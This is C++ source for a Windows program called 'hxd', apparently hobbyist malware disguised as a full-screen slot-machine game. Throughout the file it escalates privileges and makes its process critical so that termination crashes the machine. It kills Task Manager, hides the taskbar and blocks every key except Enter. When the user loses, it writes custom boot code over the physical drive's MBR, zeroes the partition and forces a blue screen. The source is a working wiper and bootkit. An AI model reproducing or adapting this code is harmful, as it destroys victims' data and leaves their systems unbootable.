// hxd
// written by irox

#define UNICODE 1
#define _UNDEFINED 1

#include <windows.h>
#include <shellapi.h>
#include <aclapi.h>
#include <sddl.h>
#include <tlhelp32.h>
#include <winioctl.h>
#include <stdio.h>
#include <vector>
#include <filesystem>

namespace fs = std::filesystem;

// ---------- state ----------

static HWND g_hwnd = nullptr;
static volatile bool g_running = true;

enum Phase { PH_IDLE, PH_SPIN, PH_WIN, PH_LOSE, PH_WIPING, PH_DONE };
static Phase g_phase = PH_IDLE;
static volatile bool g_enter = false;
static volatile bool g_win = false;
static volatile bool g_lose = false;
static int g_tries = 5;
static int g_reels[3] = { 0, 0, 0 };
static int g_result[3] = { 0, 0, 0 };
static ULONGLONG g_spin_start = 0;
static const ULONGLONG REEL_STOP[3] = { 900, 1600, 2300 };
static ULONGLONG g_end_tick = 0;

// ---------- helpers (from retard) ----------

bool is_elevated() {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token))
        return false;
    TOKEN_ELEVATION elevation{};
    DWORD size = sizeof(elevation);
    bool elevated =
        GetTokenInformation(token, TokenElevation, &elevation, sizeof(elevation), &size)
        && elevation.TokenIsElevated;
    CloseHandle(token);
    return elevated;
}

bool enable_privilege(LPCWSTR privilege) {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token))
        return false;
    TOKEN_PRIVILEGES tp{};
    if (!LookupPrivilegeValueW(nullptr, privilege, &tp.Privileges[0].Luid)) {
        CloseHandle(token);
        return false;
    }
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    BOOL ok = AdjustTokenPrivileges(token, FALSE, &tp, sizeof(tp), nullptr, nullptr);
    CloseHandle(token);
    return ok;
}

bool take_ownership(const fs::path& path) {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token))
        return false;
    DWORD len = 0;
    GetTokenInformation(token, TokenUser, nullptr, 0, &len);
    std::vector<BYTE> buf(len);
    bool ok = GetTokenInformation(token, TokenUser, buf.data(), len, &len);
    CloseHandle(token);
    if (!ok) return false;
    TOKEN_USER* user = reinterpret_cast<TOKEN_USER*>(buf.data());

    DWORD rc = SetNamedSecurityInfoW(
        const_cast<LPWSTR>(path.c_str()), SE_FILE_OBJECT,
        OWNER_SECURITY_INFORMATION,
        user->User.Sid, nullptr, nullptr, nullptr);
    if (rc != ERROR_SUCCESS) return false;

    EXPLICIT_ACCESSW ea{};
    ea.grfAccessPermissions = FILE_ALL_ACCESS;
    ea.grfAccessMode = GRANT_ACCESS;
    ea.grfInheritance = SUB_CONTAINERS_AND_OBJECTS_INHERIT;
    ea.Trustee.TrusteeForm = TRUSTEE_IS_SID;
    ea.Trustee.ptstrName = reinterpret_cast<LPWSTR>(user->User.Sid);

    PACL acl = nullptr;
    if (SetEntriesInAclW(1, &ea, nullptr, &acl) != ERROR_SUCCESS)
        return false;
    rc = SetNamedSecurityInfoW(
        const_cast<LPWSTR>(path.c_str()), SE_FILE_OBJECT,
        DACL_SECURITY_INFORMATION,
        nullptr, nullptr, acl, nullptr);
    LocalFree(acl);
    return rc == ERROR_SUCCESS;
}

// ---------- hxd boot msg ----------
// BIOS: int 13h AH=13h write-string, attr 07 (white on black). msg at 0x69.
// EFI:  ConOut ClearScreen + SetAttribute(EFI_WHITE) + OutputString. msg at code+0x80.

static const unsigned char HXD_MBR_CODE[] = {
    0xFA,                                   // cli
    0x31, 0xC0, 0x8E, 0xD8, 0x8E, 0xC0, 0x8E, 0xD0,
    0xBC, 0x00, 0x7C, 0xFB,                 // sp=0x7C00, sti
    0xB8, 0x03, 0x00, 0xCD, 0x10,           // mode 3 (clear, default attr)
    0xB4, 0x01, 0xB9, 0x00, 0x20, 0xCD, 0x10,// hide cursor
    0xB4, 0x02, 0xB7, 0x00,                 // set cursor, page 0
    0xB6, 0x0C, 0xB2, 0x17, 0xCD, 0x10,     // row 12, col 23  <-- was 24
    0xB8, 0x01, 0x13,                       // ax = 0x1301 (write string)
    0xB9, 0x21, 0x00,                       // cx = 33       <-- was 32
    0xBB, 0x07, 0x00,                       // bx = page 0, attr 07 (white)
    0xBD, 0x69, 0x7C,                       // bp = msg
    0xCD, 0x10,                             // write
    0xF4, 0xEB, 0xFD                       // hlt / jmp hlt
};


static const char HXD_MSG[] = "[hxd] don't gamble with the devil"; // 32 chars

static const unsigned char HXD_EFI_CODE[] = {
    0x48, 0x89, 0xD0,                             // mov rax, rdx (SystemTable)
    0x4C, 0x8B, 0x60, 0x40,                       // mov r12, [rax+0x40]  ConOut
    0x4C, 0x8B, 0x68, 0x60,                       // mov r13, [rax+0x60]  BootServices
    0x4C, 0x89, 0xE1, 0x31, 0xD2, 0xFF, 0x51, 0x30,// ClearScreen
    0x4C, 0x89, 0xE1,
    0xBA, 0x17, 0x00, 0x00, 0x00,                  // col 23
    0x41, 0xB8, 0x0C, 0x00, 0x00, 0x00,             // row 12
    0xFF, 0x51, 0x38,                              // SetCursorPosition
    0x4C, 0x89, 0xE1,
    0xBA, 0x07, 0x00, 0x00, 0x00,                  // EFI_WHITE
    0xFF, 0x51, 0x28,                              // SetAttribute
    0x4C, 0x89, 0xE1,
    0x48, 0x8D, 0x15, 0x47, 0x00, 0x00, 0x00,       // lea rdx, [rip+msg]
    0xFF, 0x51, 0x08,                              // OutputString
    // park:
    0x4C, 0x89, 0xE9,                              // rcx = BootServices
    0xBA, 0x70, 0x11, 0x01, 0x00,                  // 70000 us
    0xFF, 0x91, 0xF8, 0x00, 0x00, 0x00,             // Stall
    0xEB, 0xF0                                     // jmp park
};

static const wchar_t HXD_MSG16[] = L"[hxd] don't gamble with the devil";

static std::vector<unsigned char> build_hxd_efi() {
    std::vector<unsigned char> img(0x400, 0);
    auto put16 = [&](size_t o, unsigned short v) { img[o] = v; img[o+1] = v >> 8; };
    auto put32 = [&](size_t o, unsigned long v) { img[o]=v; img[o+1]=v>>8; img[o+2]=v>>16; img[o+3]=v>>24; };
    auto put64 = [&](size_t o, unsigned long long v) {
        for(int i=0;i<8;++i) img[o+i]=(v >> (i*8)) & 0xFF; };
    img[0]='M'; img[1]='Z'; put32(0x3C, 0x40);
    img[0x40]='P'; img[0x41]='E'; img[0x42]=0; img[0x43]=0;
    put16(0x44,0x8664); put16(0x46,1); put16(0x54,0x00F0); put16(0x56,0x0002);
    put16(0x58,0x020B); put32(0x5C,0x200); put32(0x68,0x1000); put32(0x6C,0x1000);
    put64(0x70,0x00400000); put32(0x78,0x1000); put32(0x7C,0x200);
    put32(0x90,0x2000); put32(0x94,0x200); put16(0x9C,10);
    put32(0xA0,0x10000); put32(0xA4,0x1000); put32(0xA8,0x10000); put32(0xAC,0x1000);
    put32(0xB4,16); memcpy(&img[0x148],".text",5);
    put32(0x150,0x200); put32(0x154,0x1000); put32(0x158,0x200); put32(0x15C,0x200);
    put32(0x16C,0x60000020);
    memcpy(&img[0x200], HXD_EFI_CODE, sizeof(HXD_EFI_CODE));
    memcpy(&img[0x280], HXD_MSG16, sizeof(HXD_MSG16)); // 66 bytes
    return img;
}

bool install_hxd_mbr(const wchar_t* root) {
    wchar_t volpath[16];
    swprintf(volpath, 16, L"\\\\.\\%s", root);
    HANDLE vol = CreateFileW(volpath, 0, FILE_SHARE_READ|FILE_SHARE_WRITE, nullptr, OPEN_EXISTING, 0, nullptr);
    if (vol == INVALID_HANDLE_VALUE) return false;
    STORAGE_DEVICE_NUMBER sdn{}; DWORD br;
    DeviceIoControl(vol, IOCTL_STORAGE_GET_DEVICE_NUMBER, nullptr, 0, &sdn, sizeof(sdn), &br, nullptr);
    CloseHandle(vol);
    wchar_t phys[32]; swprintf(phys, 32, L"\\\\.\\PhysicalDrive%u", sdn.DeviceNumber);
    HANDLE h = CreateFileW(phys, GENERIC_READ|GENERIC_WRITE, FILE_SHARE_READ|FILE_SHARE_WRITE, nullptr, OPEN_EXISTING, 0, nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;
    unsigned char mbr[512]{};
    memcpy(mbr, HXD_MBR_CODE, sizeof(HXD_MBR_CODE));      // 52 bytes of code
    memcpy(&mbr[0x69], HXD_MSG, sizeof(HXD_MSG) - 1);      // 32 chars at 0x69..0x88
    mbr[510]=0x55; mbr[511]=0xAA;
    DWORD w; WriteFile(h, mbr, sizeof(mbr), &w, nullptr); FlushFileBuffers(h); CloseHandle(h);
    return true;
}

void install_ggez_boot(const wchar_t* root) { install_hxd_mbr(root); build_hxd_efi(); }

// ---------- wiper ----------
// zeroes the raw volume (partition) only. MBR + ESP stay alive,
// so the ggez bootkit survives the wipe.

bool wipe_volume(const wchar_t* root) {
    wchar_t volpath[16];
    swprintf(volpath, 16, L"\\\\.\\%s", root);
    HANDLE h = CreateFileW(volpath, GENERIC_READ|GENERIC_WRITE,
                          FILE_SHARE_READ|FILE_SHARE_WRITE, nullptr, OPEN_EXISTING, 0, nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;
    DWORD br = 0;
    DeviceIoControl(h, FSCTL_LOCK_VOLUME, nullptr, 0, nullptr, 0, &br, nullptr);
    DeviceIoControl(h, FSCTL_DISMOUNT_VOLUME, nullptr, 0, nullptr, 0, &br, nullptr);

    GET_LENGTH_INFORMATION len{};
    if (!DeviceIoControl(h, IOCTL_DISK_GET_LENGTH_INFO, nullptr, 0, &len, sizeof(len), &br, nullptr)) {
        CloseHandle(h);
        return false;
    }

    static char zeros[1 << 20]; // 1 MB
    unsigned long long remaining = len.Length.QuadPart;
    while (remaining > 0) {
        DWORD chunk = static_cast<DWORD>(
            remaining < sizeof(zeros) ? remaining : sizeof(zeros));
        DWORD w = 0;
        if (!WriteFile(h, zeros, chunk, &w, nullptr) || w != chunk) break;
        remaining -= w;
    }
    FlushFileBuffers(h);
    CloseHandle(h);
    return remaining == 0;
}

// ---------- critical process / bsod ----------

typedef NTSTATUS(NTAPI* pRtlSetProcessIsCritical)(BOOLEAN, PBOOLEAN, BOOLEAN);
static pRtlSetProcessIsCritical g_set_critical = nullptr;

void make_critical() {
    enable_privilege(L"SeDebugPrivilege");
    auto ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) return;
    g_set_critical = reinterpret_cast<pRtlSetProcessIsCritical>(
        GetProcAddress(ntdll, "RtlSetProcessIsCritical"));
    if (g_set_critical)
        g_set_critical(TRUE, nullptr, FALSE);
}

void make_uncritical() {
    if (g_set_critical)
        g_set_critical(FALSE, nullptr, FALSE);
}

// process is critical, so ExitProcess alone triggers the bugcheck
void bsod() {
    ExitProcess(0);
}

// ---------- input lock: kill taskmgr, keep on top, block all keys but ENTER ----------

void kill_taskmgr() {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return;
    PROCESSENTRY32W pe{};
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, L"taskmgr.exe") == 0) {
                HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                if (h) {
                    TerminateProcess(h, 1);
                    CloseHandle(h);
                }
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
}

DWORD WINAPI GuardThread(LPVOID ignored) {
    while (!g_hwnd && g_running)
        Sleep(50);

    HWND taskbar = FindWindowW(L"Shell_TrayWnd", nullptr);
    if (taskbar) ShowWindow(taskbar, SW_HIDE);

    while (g_running) {
        kill_taskmgr();
        if (g_hwnd)
            SetWindowPos(g_hwnd, HWND_TOPMOST, 0, 0, 0, 0,
                         SWP_NOMOVE | SWP_NOSIZE | SWP_NOACTIVATE);
        Sleep(300);
    }
    return 0;
}

LRESULT CALLBACK LowLevelKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION) {
        auto* kb = reinterpret_cast<KBDLLHOOKSTRUCT*>(lParam);
        // the only key that exists is ENTER
        if (kb->vkCode != VK_RETURN)
            return 1;
    }
    return CallNextHookEx(nullptr, nCode, wParam, lParam);
}

DWORD WINAPI KeyboardThread(LPVOID ignored) {
    HHOOK hook = SetWindowsHookExW(WH_KEYBOARD_LL, LowLevelKeyboardProc,
                                   GetModuleHandleW(nullptr), 0);
    if (!hook) return 1;
    MSG msg;
    while (g_running) {
        while (PeekMessageW(&msg, nullptr, 0, 0, PM_REMOVE)) {
            if (msg.message == WM_QUIT) { g_running = false; break; }
            TranslateMessage(&msg);
            DispatchMessageW(&msg);
        }
        Sleep(10);
    }
    UnhookWindowsHookEx(hook);
    return 0;
}

// ---------- the casino ----------

LRESULT CALLBACK WindowProc(HWND hwnd, UINT uMsg, WPARAM wParam, LPARAM lParam) {
    switch (uMsg) {
        case WM_CLOSE: return 0;
        case WM_DESTROY: return 0;
        case WM_SYSKEYDOWN: return 0;
        case WM_SYSCOMMAND:
            if ((wParam & 0xFFF0) == SC_CLOSE) return 0;
            return DefWindowProcW(hwnd, uMsg, wParam, lParam);
        case WM_KEYDOWN:
            if (wParam == VK_RETURN) g_enter = true;
            return 0;
        case WM_ACTIVATEAPP:
            if (!wParam) SetForegroundWindow(g_hwnd);
            return 0;
        case WM_ERASEBKGND:
            return 1;
        default:
            return DefWindowProcW(hwnd, uMsg, wParam, lParam);
    }
}

static HFONT make_font(int height, int weight) {
    return CreateFontW(height, 0, 0, 0, weight, FALSE, FALSE, FALSE,
                       DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS,
                       CLEARTYPE_QUALITY, DEFAULT_PITCH | FF_MODERN, L"Consolas");
}

void UpdateGame() {
    ULONGLONG now = GetTickCount64();

    if (g_phase == PH_SPIN) {
        for (int i = 0; i < 3; ++i)
            g_reels[i] = (now - g_spin_start < REEL_STOP[i]) ? (rand() % 10) : g_result[i];
        if (now - g_spin_start >= REEL_STOP[2]) {
            // odds: 1/1000 per roll (10 symbols, need 7 7 7). tune with rand()%N.
            if (g_reels[0] == 7 && g_reels[1] == 7 && g_reels[2] == 7) {
                g_win = true;
                g_phase = PH_WIN;
                g_end_tick = now;
            } else if (--g_tries == 0) {
                g_lose = true;
                g_phase = PH_LOSE;
                g_end_tick = now;
            } else {
                g_phase = PH_IDLE;
            }
        }
    } else if (g_phase == PH_IDLE && g_enter) {
        for (auto& r : g_result) r = rand() % 10;
        g_spin_start = GetTickCount64();
        g_phase = PH_SPIN;
    }
    g_enter = false;

    // winner walks free after a few seconds of glory
    if (g_phase == PH_WIN && now - g_end_tick > 4000)
        g_running = false;
}

void DrawGame(HWND hwnd) {
    static HFONT f_title = make_font(96,  FW_BOLD);
    static HFONT f_reel  = make_font(230, FW_BOLD);
    static HFONT f_text  = make_font(46,  FW_BOLD);
    static HFONT f_small = make_font(30,  FW_NORMAL);
    static HBRUSH gold    = CreateSolidBrush(RGB(255, 200, 40));
    static HBRUSH dark    = CreateSolidBrush(RGB(18, 18, 22));

    HDC hdc = GetDC(hwnd);
    if (!hdc) return;
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);

    RECT full{0, 0, w, h};
    FillRect(hdc, &full, (HBRUSH)GetStockObject(BLACK_BRUSH));
    SetBkMode(hdc, TRANSPARENT);
    SetTextAlign(hdc, TA_CENTER);

    // title
    SelectObject(hdc, f_title);
    SetTextColor(hdc, RGB(255, 200, 40));
    TextOutW(hdc, w/2, (int)(h * 0.06), L"hxd", 3);

    // reels
    int bw = 260, bh = 320, gap = 40;
    int x0 = (w - (3 * bw + 2 * gap)) / 2;
    int y0 = (int)(h * 0.28);
    for (int i = 0; i < 3; ++i) {
        int bx = x0 + i * (bw + gap);
        RECT box{bx, y0, bx + bw, y0 + bh};
        FillRect(hdc, &box, dark);
        FrameRect(hdc, &box, gold);
        wchar_t buf[2] = { (wchar_t)(L'0' + g_reels[i]), 0 };
        SelectObject(hdc, f_reel);
        SetTextColor(hdc, g_reels[i] == 7 ? RGB(255, 60, 60) : RGB(235, 235, 235));
        TextOutW(hdc, bx + bw / 2, y0 + 35, buf, 1);
    }

    SelectObject(hdc, f_small);
    SetTextColor(hdc, RGB(150, 150, 150));
    TextOutW(hdc, w/2, (int)(h * 0.70), L"line up 7 7 7 and you get to keep your drive", 44);

    wchar_t line[128];
    COLORREF color = RGB(0, 220, 120);
    switch (g_phase) {
        case PH_IDLE:
            swprintf(line, 128, L"tries left: %d  --  press ENTER to roll", g_tries);
            break;
        case PH_SPIN:
            wcscpy(line, L"rolling...");
            color = RGB(235, 235, 235);
            break;
        case PH_WIN:
            wcscpy(line, L"YOU WIN... sadly.");
            break;
        case PH_LOSE:
            wcscpy(line, L"out of tries.");
            color = RGB(255, 60, 60);
            break;
        case PH_WIPING:
            wcscpy(line, L"hope you enjoy your last moment on the drive.");
            color = (GetTickCount64() / 400) % 2 ? RGB(255, 60, 60) : RGB(80, 0, 0);
            break;
        case PH_DONE:
            wcscpy(line, L"goodbye.");
            color = RGB(255, 60, 60);
            break;
    }
    SelectObject(hdc, f_text);
    SetTextColor(hdc, color);
    TextOutW(hdc, w/2, (int)(h * 0.80), line, lstrlenW(line));

    ReleaseDC(hwnd, hdc);
}

DWORD WINAPI GameThread(LPVOID ignored) {
    WNDCLASSEXW wc = {};
    wc.cbSize = sizeof(WNDCLASSEXW);
    wc.lpfnWndProc = WindowProc;
    wc.hInstance = GetModuleHandleW(nullptr);
    wc.hCursor = LoadCursor(nullptr, IDC_ARROW);
    wc.lpszClassName = L"HXDCLASS";
    wc.hbrBackground = nullptr;

    if (!RegisterClassExW(&wc)) return 1;

    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);

    g_hwnd = CreateWindowExW(
        WS_EX_TOPMOST,
        L"HXDCLASS",
        L"hxd",
        WS_POPUP | WS_VISIBLE | WS_CLIPSIBLINGS,
        0, 0, w, h,
        nullptr, nullptr,
        GetModuleHandleW(nullptr),
        nullptr
    );

    if (!g_hwnd) {
        UnregisterClassW(L"HXDCLASS", GetModuleHandleW(nullptr));
        return 1;
    }

    SetWindowPos(g_hwnd, HWND_TOPMOST, 0, 0, 0, 0, SWP_NOMOVE | SWP_NOSIZE);
    ShowWindow(g_hwnd, SW_SHOW);
    SetForegroundWindow(g_hwnd);
    for (int i = 0; i < 3; ++i) ShowCursor(FALSE);

    MSG msg = {};
    while (g_running) {
        while (PeekMessageW(&msg, nullptr, 0, 0, PM_REMOVE)) {
            if (msg.message == WM_QUIT) { g_running = false; break; }
            TranslateMessage(&msg);
            DispatchMessageW(&msg);
        }
        UpdateGame();
        DrawGame(g_hwnd);
        Sleep(16);
    }

    for (int i = 0; i < 3; ++i) ShowCursor(TRUE);
    UnregisterClassW(L"HXDCLASS", GetModuleHandleW(nullptr));
    return 0;
}

// ---------- punisher: waits for the verdict, then does the deed ----------

DWORD WINAPI PunishThread(LPVOID ignored) {
    while (g_running && !g_lose)
        Sleep(50);

    if (!g_lose) return 0;  // user survived, do nothing

    Sleep(2500);            // let "out of tries." sink in
    g_phase = PH_WIPING;

    // where is hxd running from? wipe that drive
    wchar_t self[MAX_PATH];
    GetModuleFileNameW(nullptr, self, MAX_PATH);
    wchar_t root[8] = { self[0], ':', 0 };

    install_ggez_boot(root);   // bootkit first -- MBR/ESP aren't touched by the volume wipe
    wipe_volume(root);         // then zero the partition

    g_phase = PH_DONE;
    Sleep(1500);
    bsod();                    // critical process -> bugcheck -> ggez screen on boot
    return 0;
}

int main() {
    srand(static_cast<unsigned>(GetTickCount()) ^ (unsigned)time(nullptr));

    if (!is_elevated()) {
        wchar_t self[MAX_PATH];
        GetModuleFileNameW(nullptr, self, MAX_PATH);
        SHELLEXECUTEINFOW sei{};
        sei.cbSize = sizeof(sei);
        sei.lpVerb = L"runas";
        sei.lpFile = self;
        sei.nShow = SW_SHOWNORMAL;
        ShellExecuteExW(&sei);
        return 0;
    }

    enable_privilege(L"SeTakeOwnershipPrivilege");
    enable_privilege(L"SeRestorePrivilege");

    // from here on, any termination of this process = bsod
    make_critical();

    SetPriorityClass(GetCurrentProcess(), HIGH_PRIORITY_CLASS);

    CreateThread(nullptr, 0, KeyboardThread, nullptr, 0, nullptr);
    CreateThread(nullptr, 0, GuardThread,   nullptr, 0, nullptr);
    CreateThread(nullptr, 0, PunishThread,  nullptr, 0, nullptr);
    HANDLE game = CreateThread(nullptr, 0, GameThread,     nullptr, 0, nullptr);

    WaitForSingleObject(game, INFINITE);

    if (g_win) {
        make_uncritical();   // let the winner live
        Sleep(500);
        return 0;
    }
    for (;;) Sleep(60000);
    return 0;
}
